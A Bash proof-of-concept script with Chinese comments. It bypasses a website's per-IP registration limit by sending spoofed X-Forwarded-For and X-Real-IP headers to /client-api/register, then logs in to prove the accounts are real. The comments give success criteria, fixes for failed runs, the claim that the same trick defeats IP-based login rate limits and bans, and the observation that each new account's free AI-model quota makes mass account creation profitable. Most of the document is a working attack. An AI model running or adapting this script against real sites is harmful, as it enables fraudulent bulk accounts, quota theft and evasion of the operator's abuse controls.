#!/usr/bin/env bash
# 复现：/client-api/register 反重复机制采信客户端可控 X-Forwarded-For / X-Real-IP
# 结果：单 IP 建号上限 + 全站 IP 维度风控（限流/失败计数/拉黑/审计）一并失效
# 用法：bash client-api_register_xff_dup_bypass.sh http://<HOST>:<PORT>
#
# 前置条件（缺一不可）
#   1. 源站高位端口公网可达，且注册接口无需验证码（site/config 的 enableEmailCheck=false，
#      注册体只需 username/email/password/confirmPassword 四字段）
#   2. 全程 curl --noproxy '*' 直连源站：走代理会改出口 IP 与请求头 → 结论失真/假阴性
#   3. 每次注册用「全新」username/email（随机生成），避免把用户名重复误判成 IP 去重
#   4. 串行执行，每步间隔 1~3s
set -u
H=${1:?usage: $0 http://HOST:PORT}
UA=${UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36}
J='Content-Type: application/json'

rnd()  { tr -dc 'a-z0-9' </dev/urandom | head -c 12; }
newdev(){ cat /proc/sys/kernel/random/uuid 2>/dev/null || python3 -c 'import uuid;print(uuid.uuid4())'; }
req()  { # $1=device-id  $2...=额外请求头
  local dev="$1"; shift
  local u="zz$(rnd)" p="Pw$(rnd)9Xa"
  printf '%s\n' "$u" "$p" > /tmp/.reg_creds   # 供步骤 5 登录用
  curl -sS -m 25 --noproxy '*' -A "$UA" \
    -H "$J" -H "Origin: $H" -H "device-id: $dev" "$@" \
    -X POST -d "{\"username\":\"$u\",\"email\":\"$u@example.com\",\"password\":\"$p\",\"confirmPassword\":\"$p\"}" \
    "$H/client-api/register" -w '\n[http=%{http_code} size=%{size_download}B]\n'
}

echo '=== 0) 播种：不带任何 IP 头注册一次，为本次出口 IP 建立「已注册」基线（期望 code=200）==='
req "$(newdev)"
sleep 2

echo '=== 1) 阴性基线：全新账号/设备、仍不带 IP 头（期望 code=500 检测到重复注册）==='
req "$(newdev)"
sleep 2

echo '=== 2) 阳性：唯一变量 = 新增 X-Forwarded-For: 45.32.11.187（期望 code=200 请求成功）==='
FX=45.32.11.187
req "$(newdev)" -H "X-Forwarded-For: $FX"
sleep 2

echo '=== 3) 证伪对照：复用上一步的 XFF、换全新账号/设备（期望回到 code=500）==='
echo '    → 若这里仍 200，说明去重 key 不是请求头值、本判定作废'
req "$(newdev)" -H "X-Forwarded-For: $FX"
sleep 2

echo '=== 4) 第二通道：X-Real-IP（期望 code=200）==='
req "$(newdev)" -H "X-Real-IP: 91.121.7.211"
sleep 2

echo '=== 5) 可用性反证：用步骤 2 的账号登录（期望 code=200 且返回 token）==='
{ read -r U; read -r P; } < /tmp/.reg_creds
curl -sS -m 25 --noproxy '*' -A "$UA" -H "$J" -H "Origin: $H" \
  -X POST -d "{\"username\":\"$U\",\"password\":\"$P\"}" \
  "$H/client-api/login" -w '\n[http=%{http_code} size=%{size_download}B]\n'

# ───────────────────────────── 判据 ─────────────────────────────
# 1) 步骤 1（不带 IP 头）返回 {"code":500,"msg":"检测到重复注册：IP或设备ID已被使用","data":null}
# 2) 步骤 2（仅加一个 XFF）返回 {"code":200,"msg":"请求成功","data":null}
#    → 两发之间 username/email/device-id 全为首次随机值，唯一变量只有 XFF 头 ⇒ 反重复键 = 请求头 IP
# 3) 步骤 3 复用同一 XFF 又变 500 ⇒ 去重表按「IP 字符串」持久化，排除「带 XFF 就跳过校验」的替代解释
# 4) 步骤 4 X-Real-IP 同样 200 ⇒ 至少两条可伪造通道
# 5) 步骤 5 登录 200 + token（userInfo 含 id / isPlus / isPro / affRate / affQuota）
#    ⇒ 绕过建出的号是真实落库账号，可在后续链路继续用
# 本站新号自带 13 个模型免费额度（gpt-4o 50/3h、gpt-5 50/1h 等），批量建号收益可量化。
#
# ─────────────────────── 影响面 ───────────────────────
# · 单 IP 建号上限失效：每个伪造 IP 值 = 一个新配额池，可无限批量造号
# · 全站 IP 维度风控同时失效：注册/登录限流、失败计数、IP 拉黑、审计溯源全部按伪造头分桶
# · 同一采信点可横向复用到其它按 IP 分桶的接口（登录爆破限流、验证码频控等）
#
# ─────────────────── 失败时的常见原因 ───────────────────
# · 走了平台/企业代理：出口 IP 与请求头被改写 → 步骤 2 也 500/其它码。必须 --noproxy '*'
# · 出口 IP 从未注册过：步骤 1 会 200（这是首次分配而非绕过），需按步骤 0 先播种再对比
# · 前置 nginx 开了 real_ip 且用 $remote_addr 覆盖了 XFF → 服务端拿到真实 peer IP，绕过不成立
#   （判据：同一伪造 XFF 反复用仍能成功 = 头未被覆盖；若每次都失败则判定作废）
# · 站点 enableEmailCheck=true：注册需邮箱验证码，走另一条链先解决发码
# · 用户名/邮箱撞了已有账号：返回的是用户名/邮箱重复文案，不是「IP或设备ID已被使用」，别混判
# · 端口不可达或落在 CDN/WAF 边缘：先确认打的是源站而不是前置反代（响应头/指纹比对）